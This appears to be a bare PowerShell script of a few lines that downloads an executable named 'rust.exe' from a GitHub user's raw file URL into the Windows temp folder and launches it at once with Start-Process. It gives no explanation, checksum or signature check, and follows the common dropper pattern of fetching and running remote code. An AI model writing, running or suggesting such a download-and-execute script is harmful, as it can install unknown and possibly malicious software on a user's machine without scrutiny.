$url = "https://github.com/reakzen/My-script/raw/refs/heads/main/rust.exe"
$file = "$env:TEMP\rust.exe"

Invoke-WebRequest $url -OutFile $file
Start-Process $file